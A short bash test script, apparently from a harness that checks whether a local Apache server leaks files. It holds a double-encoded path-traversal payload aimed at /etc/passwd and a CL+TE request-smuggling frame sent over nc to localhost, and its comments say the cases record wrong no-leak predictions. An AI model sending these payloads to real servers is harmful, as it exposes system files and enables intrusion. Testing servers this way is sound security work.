#!/bin/bash
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# conservative no-leak expectation. Every case here documents a prediction that
# is WRONG: Apache leaks where a reasonable analyst would expect no leak
# (false positive). These intentionally FAIL the assertion.
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | nc localhost "$PORT" > "$log" 2>&1
    check "$name" "$log" no
}

echo "== 1. Surprise leak: CL+TE smuggling frame is not rejected (honors TE) =="
fp_clte() {
    printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp1_cl_te_not_rejected fp_clte

finish